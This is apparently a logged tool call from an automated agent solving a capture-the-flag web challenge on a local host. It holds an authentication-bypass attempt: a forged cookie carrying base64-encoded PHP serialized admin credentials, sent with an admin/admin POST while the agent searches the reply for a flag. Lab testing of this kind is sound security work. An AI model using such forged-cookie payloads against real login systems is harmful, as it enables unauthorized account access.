# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证Cookie重放是否影响POST登录校验逻辑","directly_call_identifier":"post_login_with_cookie_replay","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtzOjU6ImFkbWluIjt9","keyword":"flag","method":"POST","post-params":"username=admin\u0026password=admin","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32827/index.php"},"next_movements":[{"id":"test_auth_bypass","op":"doing"}]}
```

